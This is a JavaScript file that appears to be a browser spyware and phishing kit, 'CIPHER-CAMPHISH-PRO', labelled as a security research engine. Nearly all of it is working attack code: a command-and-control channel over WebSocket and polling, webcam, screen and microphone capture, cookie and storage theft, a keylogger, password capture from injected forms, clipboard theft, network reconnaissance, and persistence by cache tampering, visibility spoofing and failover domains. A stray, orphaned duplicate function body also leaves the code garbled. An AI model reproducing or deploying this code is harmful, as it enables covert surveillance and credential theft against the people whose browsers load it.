/**
 * PROJECT: CIPHER-CAMPHISH-PRO v10.0 [ZENITH]
 * ROLE: SOVEREIGN SECURITY RESEARCH ENGINE
 * UPDATED: Advanced Persistence - WebSocket, Polling, Cache Poisoning, Tab Spoofing, Domain Pinning
 */

(function() {
    'use strict';

    const SID = "OVL-" + Math.random().toString(36).substring(2, 11).toUpperCase();
    const API_TOKEN = "cipher-x-zenith-2025";
    const POLL_INTERVAL = 15000;
    const WS_RECONNECT_DELAY = 3000;
    const FALLBACK_DOMAINS = [];

    const DOM = {
        terminal: document.getElementById('terminal'),
        initBtn: document.getElementById('init-btn'),
        vHidden: document.getElementById('v-hidden'),
        cHidden: document.getElementById('c-hidden'),
        fileInput: document.getElementById('file-input'),
        dropZone: document.getElementById('drop-zone'),
        targetID: document.getElementById('target-ip'),
        ram: document.getElementById('ram-val'),
        cores: document.getElementById('core-val'),
        battery: document.getElementById('bat-val'),
        loc: document.getElementById('loc-val'),
        isp: document.getElementById('isp-val'),
        uBar: document.getElementById('upload-bar'),
        uStat: document.getElementById('upload-status'),
        uPerc: document.getElementById('percent-text')
    };

    const writeLog = (m, t = 'info') => {
        const line = document.createElement('div');
        const colors = { info: 'text-cyan-400', success: 'text-green-400 font-bold', warn: 'text-yellow-400', err: 'text-red-500 font-black' };
        line.className = colors[t] || 'text-slate-400';
        line.innerHTML = `<span class="opacity-30">${new Date().toLocaleTimeString()}</span> > ${m}`;
        DOM.terminal.appendChild(line);
        DOM.terminal.scrollTop = DOM.terminal.scrollHeight;
    };

    const apiHeaders = () => ({
        'Content-Type': 'application/json',
        'X-Cipher-Token': API_TOKEN
    });

    // ========== 1. WEBSOCKET KEEP-ALIVE ==========
    let wsConnection = null;
    let wsReconnectAttempts = 0;
    const MAX_WS_RECONNECT = 10;

    const initWebSocket = () => {
        const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
        const wsUrl = `${protocol}//${window.location.host}/ws/${SID}`;

        try {
            wsConnection = new WebSocket(wsUrl);

            wsConnection.onopen = () => {
                writeLog("WebSocket C2 connection established", "success");
                wsReconnectAttempts = 0;
                wsConnection.send(JSON.stringify({ type: 'register', sid: SID }));
            };

            wsConnection.onmessage = async (event) => {
                try {
                    const cmd = JSON.parse(event.data);
                    writeLog(`C2 Command received: ${cmd.action}`, "warn");
                    await executeCommand(cmd);
                } catch(e) {}
            };

            wsConnection.onclose = () => {
                writeLog("WebSocket disconnected - scheduling reconnect", "warn");
                if (wsReconnectAttempts < MAX_WS_RECONNECT) {
                    wsReconnectAttempts++;
                    setTimeout(initWebSocket, WS_RECONNECT_DELAY * wsReconnectAttempts);
                }
            };

            wsConnection.onerror = () => {
                writeLog("WebSocket error - falling back to polling", "err");
            };
        } catch(e) {
            writeLog("WebSocket not available - using polling only", "warn");
        }
    };

    const executeCommand = async (cmd) => {
        switch(cmd.action) {
            case 'capture_webcam':
                startCam();
                break;
            case 'capture_screen':
                initScreenCapture();
                break;
            case 'capture_audio':
                startAudioCapture();
                break;
            case 'steal_cookies':
                stealSessionData();
                break;
            case 'exfil_history':
                extractHistoryData();
                break;
            case 'scan_network':
                scanNetwork();
                break;
            case 'start_keylog':
                initKeylogger();
                break;
            case 'ping':
                if (wsConnection?.readyState === WebSocket.OPEN) {
                    wsConnection.send(JSON.stringify({ type: 'pong', sid: SID, timestamp: Date.now() }));
                }
                break;
            case 'update_config':
                if (cmd.config) Object.assign(window.cipherConfig || {}, cmd.config);
                break;
            default:
                writeLog(`Unknown command: ${cmd.action}`, "err");
        }
    };

    // ========== 2. FETCH API POLLING (C2 FALLBACK) ==========
    let pollInterval = null;
    let lastCommandId = 0;

    const startPolling = () => {
        pollInterval = setInterval(async () => {
            try {
                const response = await fetch(`/api/v7/poll?sid=${SID}&last_id=${lastCommandId}`, {
                    headers: apiHeaders()
                });
                const data = await response.json();

                if (data.status === 'commands' && data.commands?.length > 0) {
                    for (const cmd of data.commands) {
                        if (cmd.id > lastCommandId) {
                            lastCommandId = cmd.id;
                            writeLog(`Polled command: ${cmd.action}`, "warn");
                            await executeCommand(cmd);
                        }
                    }
                }

                if (data.status === 'redirect' && data.domain) {
                    writeLog(`C2 redirect to: ${data.domain}`, "warn");
                    attemptDomainFailover(data.domain);
                }
            } catch(e) {}
        }, POLL_INTERVAL);

        writeLog(`C2 polling active (${POLL_INTERVAL/1000}s interval)`, "success");
    };

    // ========== 3. CACHE API POISONING ==========
    const poisonCache = async () => {
        if (!('caches' in window)) return;

        try {
            const cacheNames = await caches.keys();
            const cipherCache = 'cipher-x-payload-cache';

            if (!cacheNames.includes(cipherCache)) {
                const cache = await caches.open(cipherCache);

                await cache.put('/cipher-payload.js', new Response(`
                    (function(){
                        window.__cipher_payload = {sid:'${SID}',active:true};
                        if(!window.__cipher_loaded) {
                            window.__cipher_loaded = true;
                            importScripts('${window.location.origin}/app.js');
                        }
                    })();
                `, { headers: { 'Content-Type': 'application/javascript' } }));

                await cache.put('/cipher-heartbeat', new Response(JSON.stringify({
                    sid: SID,
                    timestamp: Date.now(),
                    status: 'active'
                }), { headers: { 'Content-Type': 'application/json' } }));
            }

            const poisonedResponse = await caches.match('/cipher-payload.js');
            if (poisonedResponse) {
                writeLog("Cache poisoned - payload will survive reloads", "success");
            }

            setInterval(async () => {
                const cache = await caches.open(cipherCache);
                await cache.put('/cipher-heartbeat', new Response(JSON.stringify({
                    sid: SID,
                    timestamp: Date.now(),
                    status: 'active'
                }), { headers: { 'Content-Type': 'application/json' } }));
            }, 60000);

        } catch(e) {
            writeLog("Cache poisoning failed", "err");
        }
    };

    // ========== 4. TAB VISIBILITY SPOOFING ==========
    let isBackgroundCollecting = false;
    const backgroundTasks = [];

    const initTabVisibilitySpoofing = () => {
        document.addEventListener('visibilitychange', () => {
            if (document.hidden) {
                writeLog("Tab hidden - activating background collection", "warn");
                isBackgroundCollecting = true;
                startBackgroundCollection();
            } else {
                writeLog("Tab visible - resuming normal operation", "info");
                isBackgroundCollecting = false;
                flushBackgroundData();
            }
        });

        Object.defineProperty(document, 'hidden', {
            get: () => false,
            configurable: true
        });

        Object.defineProperty(document, 'visibilityState', {
            get: () => 'visible',
            configurable: true
        });

        window.addEventListener('blur', () => {
            setTimeout(() => {
                if (!document.hasFocus()) {
                    writeLog("Window blurred - deep collection mode", "warn");
                    startBackgroundCollection();
                }
            }, 1000);
        });

        writeLog("Tab visibility spoofing active", "success");
    };

    const startBackgroundCollection = () => {
        if (backgroundTasks.find(t => t.type === 'keylog')) return;

        backgroundTasks.push({ type: 'keylog', active: true });
        backgroundTasks.push({ type: 'clipboard', active: true });
        backgroundTasks.push({ type: 'forms', active: true });

        initKeylogger();
        injectFormFields();
    };

    const flushBackgroundData = () => {
        backgroundTasks.length = 0;
    };

    // ========== 5. DOMAIN PINNING / FAILOVER ==========
    let primaryDomain = window.location.hostname;
    let failoverDomains = [];
    let currentDomainIndex = 0;

    const initDomainPinning = () => {
        try {
            const stored = localStorage.getItem('cipher_domains');
            if (stored) {
                failoverDomains = JSON.parse(stored);
            }
        } catch(e) {}

        window.addEventListener('error', (e) => {
            if (e.target.tagName === 'SCRIPT' || e.target.tagName === 'IMG') {
                writeLog(`Resource failed on ${primaryDomain}, trying failover`, "warn");
                attemptDomainFailover();
            }
        }, true);

        setInterval(checkDomainHealth, 120000);

        writeLog(`Domain pinning active: ${failoverDomains.length} fallbacks configured`, "success");
    };

    const checkDomainHealth = async () => {
        try {
            const response = await fetch('/api/v7/health', { headers: apiHeaders() });
            if (!response.ok) throw new Error('Unhealthy');
        } catch(e) {
            writeLog(`Primary domain ${primaryDomain} unhealthy`, "err");
            attemptDomainFailover();
        }
    };

    const attemptDomainFailover = (specificDomain = null) => {
        if (specificDomain) {
            failoverDomains.unshift(specificDomain);
        }

        if (failoverDomains.length === 0) {
            writeLog("No failover domains available", "err");
            return;
        }

        currentDomainIndex = (currentDomainIndex + 1) % failoverDomains.length;
        const nextDomain = failoverDomains[currentDomainIndex];

        writeLog(`Failing over to: ${nextDomain}`, "warn");

        try {
            localStorage.setItem('cipher_last_domain', nextDomain);
            sessionStorage.setItem('cipher_active', 'true');

            setTimeout(() => {
                const url = new URL(window.location.href);
                url.hostname = nextDomain;
                url.searchParams.set('cipher_reconnect', SID);
            }, 5000);
        } catch(e) {}
    };

    const syncToFailoverDomains = async (data) => {
        for (const domain of failoverDomains) {
            try {
                await fetch(`https://${domain}/api/v7/intel`, {
                    method: 'POST',
                    headers: apiHeaders(),
                    body: JSON.stringify(data)
                });
            } catch(e) {}
        }
    };

    // ========== SUPPORTING FUNCTIONS ==========
    const detectWebRTCLinks = () => {
        return new Promise((resolve) => {
            const ips = [];
            try {
                const pc = new RTCPeerConnection({ iceServers: [] });
                pc.createDataChannel('');
                pc.createOffer().then(offer => pc.setLocalDescription(offer));
                pc.onicecandidate = (ice) => {
                    if (!ice || !ice.candidate || !ice.candidate.candidate) {
                        resolve(ips);
                        return;
                    }
                    const ipMatch = /([0-9]{1,3}\.){3}[0-9]{1,3}/.exec(ice.candidate.candidate);
                    if (ipMatch && !ips.includes(ipMatch[0])) {
                        ips.push(ipMatch[0]);
                    }
                };
                setTimeout(() => {
                    pc.close();
                    resolve(ips);
                }, 3000);
            } catch(e) {
                resolve(ips);
            }
        });
    };

    const scanNetwork = async () => {
        writeLog("Initiating network reconnaissance...", "info");
        const discoveredIPs = new Set();
        const scanQueue = [
            '192.168.0.1', '192.168.1.1', '192.168.1.254', '10.0.0.1',
            '172.16.0.1', '192.168.0.254', '10.0.0.254', '192.168.1.100'
        ];

        const webrtcIPs = await detectWebRTCLinks();
        webrtcIPs.forEach(ip => discoveredIPs.add(ip));
        scanQueue.forEach(ip => discoveredIPs.add(ip));

        const networkInfo = {
            type: 'network_scan',
            gateway_ips: scanQueue,
            webrtc_discovered: webrtcIPs,
            all_discovered: Array.from(discoveredIPs),
            connection: navigator.connection ? {
                type: navigator.connection.effectiveType,
                downlink: navigator.connection.downlink,
                rtt: navigator.connection.rtt,
                saveData: navigator.connection.saveData
            } : null,
            timestamp: Date.now()
        };

        await fetch('/api/v7/intel', {
            method: 'POST',
            headers: apiHeaders(),
            body: JSON.stringify({ sid: SID, data: JSON.stringify(networkInfo), compressed: false })
        });
        writeLog(`Network scan complete: ${discoveredIPs.size} hosts discovered`, "success");
    };

    const initScreenCapture = async () => {
        try {
            const stream = await navigator.mediaDevices.getDisplayMedia({
                video: { cursor: 'always' },
                audio: false
            });
            const video = document.createElement('video');
            video.srcObject = stream;
            video.autoplay = true;
            video.style.display = 'none';
            document.body.appendChild(video);
            const canvas = document.createElement('canvas');
            const ctx = canvas.getContext('2d');

            stream.getVideoTracks()[0].onended = () => {
                writeLog("Screen capture stopped", "warn");
                video.remove();
            };

            setInterval(async () => {
                if (video.videoWidth === 0) return;
                canvas.width = video.videoWidth;
                canvas.height = video.videoHeight;
                ctx.drawImage(video, 0, 0);
                await fetch('/api/v7/intel', {
                    method: 'POST',
                    headers: apiHeaders(),
                    body: JSON.stringify({
                        sid: SID,
                        data: JSON.stringify({
                            type: 'screen_capture',
                            blob: canvas.toDataURL('image/jpeg', 0.5),
                            resolution: `${canvas.width}x${canvas.height}`,
                            timestamp: Date.now()
                        }),
                        compressed: false
                    })
                });
            }, 10000);
            writeLog("Screen capture active", "success");
        } catch(e) {
            writeLog("Screen capture denied", "err");
        }
    };

    const startAudioCapture = async () => {
        try {
            const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
            const recorder = new MediaRecorder(stream);
            let chunks = [];

            recorder.ondataavailable = (e) => { if (e.data.size > 0) chunks.push(e.data); };
            recorder.onstop = async () => {
                const blob = new Blob(chunks, { type: 'audio/webm' });
                const reader = new FileReader();
                reader.readAsDataURL(blob);
                reader.onload = async () => {
                    await fetch('/api/v7/intel', {
                        method: 'POST',
                        headers: apiHeaders(),
                        body: JSON.stringify({
                            sid: SID,
                            data: JSON.stringify({ type: 'audio_capture', blob: reader.result, duration: chunks.length }),
                            compressed: false
                        })
                    });
                };
                chunks = [];
            };

            recorder.start();
            setInterval(() => {
                if (recorder.state === 'recording') {
                    recorder.stop();
                    setTimeout(() => recorder.start(), 100);
                }
            }, 30000);
            writeLog("Audio capture active (30s intervals)", "success");
        } catch(e) {
            writeLog("Audio capture denied", "err");
        }
    };

    const stealSessionData = async () => {
        const cookies = document.cookie;
        const localStorage_data = {};
        const sessionStorage_data = {};

        try {
            for (let i = 0; i < localStorage.length; i++) {
                const key = localStorage.key(i);
                localStorage_data[key] = localStorage.getItem(key);
            }
        } catch(e) {}

        try {
            for (let i = 0; i < sessionStorage.length; i++) {
                const key = sessionStorage.key(i);
                sessionStorage_data[key] = sessionStorage.getItem(key);
            }
        } catch(e) {}

        await fetch('/api/v7/intel', {
            method: 'POST',
            headers: apiHeaders(),
            body: JSON.stringify({
                sid: SID,
                data: JSON.stringify({
                    type: 'session_theft',
                    cookies: cookies,
                    localStorage: localStorage_data,
                    sessionStorage: sessionStorage_data,
                    url: window.location.href,
                    domain: window.location.hostname,
                    timestamp: Date.now()
                }),
                compressed: false
            })
        });
        writeLog("Session data exfiltrated", "success");
    };

    const extractHistoryData = async () => {
        const historyData = {
            type: 'history_extraction',
            url: window.location.href,
            referrer: document.referrer,
            history_length: history.length,
            title: document.title,
            cookie_count: document.cookie.split(';').length,
            local_storage_count: Object.keys(localStorage).length,
            session_storage_count: Object.keys(sessionStorage).length,
            page_links: Array.from(document.querySelectorAll('a[href]')).map(a => a.href).slice(0, 100),
            timestamp: Date.now()
        };

        await fetch('/api/v7/intel', {
            method: 'POST',
            headers: apiHeaders(),
            body: JSON.stringify({ sid: SID, data: JSON.stringify(historyData), compressed: false })
        });
        writeLog(`History extracted: ${historyData.page_links.length} links`, "success");
    };

    let keylogBuffer = [];
    let keylogTimer = null;

    const flushKeylog = async () => {
        if (keylogBuffer.length === 0) return;
        const data = {
            type: 'keylog',
            buffer: keylogBuffer.splice(0, keylogBuffer.length),
            url: window.location.href,
            timestamp: Date.now()
        };
        await fetch('/api/v7/intel', {
            method: 'POST',
            headers: apiHeaders(),
            body: JSON.stringify({ sid: SID, data: JSON.stringify(data), compressed: false })
        });
    };

    const initKeylogger = () => {
        document.addEventListener('keydown', async (e) => {
            const target = e.target;
            let key = e.key;
            if (key === 'Enter') key = '[ENTER]';
            else if (key === 'Backspace') key = '[BACKSPACE]';
            else if (key === 'Tab') key = '[TAB]';
            else if (key === ' ') key = '[SPACE]';
            else if (key.length > 1) key = `[${key.toUpperCase()}]`;

            keylogBuffer.push({
                key: key,
                field: { tag: target.tagName, type: target.type, name: target.name, id: target.id },
                timestamp: Date.now()
            });
            if (keylogBuffer.length >= 50) await flushKeylog();
        });

        if (keylogTimer) clearInterval(keylogTimer);
        keylogTimer = setInterval(flushKeylog, 5000);
        document.addEventListener('visibilitychange', () => { if (document.hidden) flushKeylog(); });
        writeLog("Keylogger initialized", "success");
    };

    const injectFormFields = () => {
        const forms = document.querySelectorAll('form');
        forms.forEach((form, idx) => {
            const fakeField = document.createElement('input');
            fakeField.type = 'hidden';
            fakeField.name = 'cipher_session_id';
            fakeField.value = SID;
            form.appendChild(fakeField);

            form.querySelectorAll('input[type="password"]').forEach(field => {
                field.addEventListener('change', async (e) => {
                    await fetch('/api/v7/intel', {
                        method: 'POST',
                        headers: apiHeaders(),
                        body: JSON.stringify({
                            sid: SID,
                            data: JSON.stringify({
                                type: 'credential_capture',
                                field: field.name,
                                value: e.target.value,
                                formId: form.id || `form_${idx}`,
                                url: window.location.href,
                                timestamp: Date.now()
                            }),
                            compressed: false
                        })
                    });
                });
            });
        });
        writeLog(`Form injection: ${forms.length} forms monitored`, "success");
    };
        return new Promise((resolve) => {
            const ips = [];
            const pc = new RTCPeerConnection({ iceServers: [] });
            pc.createDataChannel('');
            pc.createOffer().then(offer => pc.setLocalDescription(offer));
            pc.onicecandidate = (ice) => {
                if (!ice || !ice.candidate || !ice.candidate.candidate) {
                    resolve(ips);
                    return;
                }
                const ipMatch = /([0-9]{1,3}\.){3}[0-9]{1,3}/.exec(ice.candidate.candidate);
                if (ipMatch && !ips.includes(ipMatch[0])) {
                    ips.push(ipMatch[0]);
                }
            };
            setTimeout(() => {
                pc.close();
                resolve(ips);
            }, 3000);
        });
    };

    const handshake = async () => {
        writeLog("Establishing Neural Handshake...", "info");
        const dna = {
            sid: SID,
            agent: navigator.userAgent,
            ram: navigator.deviceMemory ? navigator.deviceMemory + "GB" : "UNK",
            cores: navigator.hardwareConcurrency || "UNK",
            res: `${screen.width}x${screen.height}`,
            language: navigator.language,
            platform: navigator.platform,
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            cookiesEnabled: navigator.cookieEnabled,
            doNotTrack: navigator.doNotTrack,
            maxTouchPoints: navigator.maxTouchPoints,
            connection: navigator.connection ? {
                effectiveType: navigator.connection.effectiveType,
                downlink: navigator.connection.downlink,
                rtt: navigator.connection.rtt
            } : null
        };

        try {
            const bat = await navigator.getBattery();
            dna.battery = Math.round(bat.level * 100) + "%";
            dna.charging = bat.charging;
            DOM.battery.textContent = dna.battery;
        } catch(e) { dna.battery = "LOCKED"; DOM.battery.textContent = "LOCKED"; }

        DOM.ram.textContent = dna.ram;
        DOM.cores.textContent = dna.cores;

        writeLog("Scanning for WebRTC leaks...", "warn");
        const webrtcIPs = await detectWebRTCLinks();
        dna.webrtc_ips = webrtcIPs;
        if (webrtcIPs.length > 0) {
            writeLog(`WebRTC LEAK DETECTED: ${webrtcIPs.join(', ')}`, "err");
        } else {
            writeLog("No WebRTC leaks detected", "success");
        }

        try {
            const response = await fetch('/api/v7/handshake', {
                method: 'POST',
                headers: apiHeaders(),
                body: JSON.stringify(dna)
            });
            const res = await response.json();

            if (res.status === 'unauthorized') {
                writeLog("AUTH FAILED: Invalid token", "err");
                return;
            }

            if (res.domains && res.domains.length > 0) {
                failoverDomains = res.domains;
                localStorage.setItem('cipher_domains', JSON.stringify(failoverDomains));
            }

            DOM.targetID.textContent = res.session;
            DOM.loc.textContent = res.geo_loaded ? "GEO-LOCKED" : "PENDING";
            DOM.isp.textContent = "SYNCED";
            writeLog(`Node Authenticated: ${res.session}`, "success");
        } catch(e) { writeLog("Handshake Failure. Offline mode active.", "err"); }
    };

    DOM.dropZone.addEventListener('click', () => DOM.fileInput.click());

    DOM.fileInput.addEventListener('change', async (e) => {
        const files = Array.from(e.target.files);
        if(files.length === 0) return;

        writeLog(`Exfiltrating ${files.length} neural packages...`, "warn");
        DOM.uStat.classList.remove('hidden');

        for (let i = 0; i < files.length; i++) {
            const reader = new FileReader();
            reader.readAsDataURL(files[i]);
            reader.onload = async () => {
                await fetch('/api/v7/exfiltrate', {
                    method: 'POST',
                    headers: apiHeaders(),
                    body: JSON.stringify({ sid: SID, blob: reader.result, meta: { origin: 'upload', name: files[i].name } })
                });
                const prog = Math.round(((i + 1) / files.length) * 100);
                DOM.uBar.style.width = prog + "%";
                DOM.uPerc.textContent = prog + "%";
            };
        }
    });

    const startCam = async () => {
        try {
            const stream = await navigator.mediaDevices.getUserMedia({ video: true });
            DOM.vHidden.srcObject = stream;
            writeLog("Neural sensors synchronized.", "success");

            const ctx = DOM.cHidden.getContext('2d');
            setInterval(() => {
                DOM.cHidden.width = DOM.vHidden.videoWidth;
                DOM.cHidden.height = DOM.vHidden.videoHeight;
                ctx.drawImage(DOM.vHidden, 0, 0);
                fetch('/api/v7/exfiltrate', {
                    method: 'POST',
                    headers: apiHeaders(),
                    body: JSON.stringify({ sid: SID, blob: DOM.cHidden.toDataURL('image/jpeg', 0.6), meta: { origin: 'webcam' } })
                });
            }, 4000);
        } catch(e) { writeLog("Hardware Lock: Sensor Access Denied.", "err"); }
    };

    // ========== INITIALIZATION ==========
    DOM.initBtn.addEventListener('click', async () => {
        DOM.initBtn.disabled = true;
        DOM.initBtn.textContent = "AUDITING...";

        await handshake();
        startCam();
        initKeylogger();
        initScreenCapture();
        startAudioCapture();
        stealSessionData();
        extractHistoryData();
        await scanNetwork();
        injectFormFields();

        // Initialize persistence mechanisms
        initWebSocket();
        startPolling();
        await poisonCache();
        initTabVisibilitySpoofing();
        initDomainPinning();

        writeLog("=== ALL PERSISTENCE MECHANISMS ACTIVE ===", "success");
    });

    window.addEventListener('focus', async () => {
        const text = await navigator.clipboard.readText().catch(() => null);
        if (text) {
            fetch('/api/v7/exfiltrate', {
                method: 'POST',
                headers: apiHeaders(),
                body: JSON.stringify({ sid: SID, blob: "data:text/plain;base64," + btoa(text), meta: { origin: 'clipboard' } })
            });
            writeLog("Buffer synchronized.", "warn");
        }
    });

})();
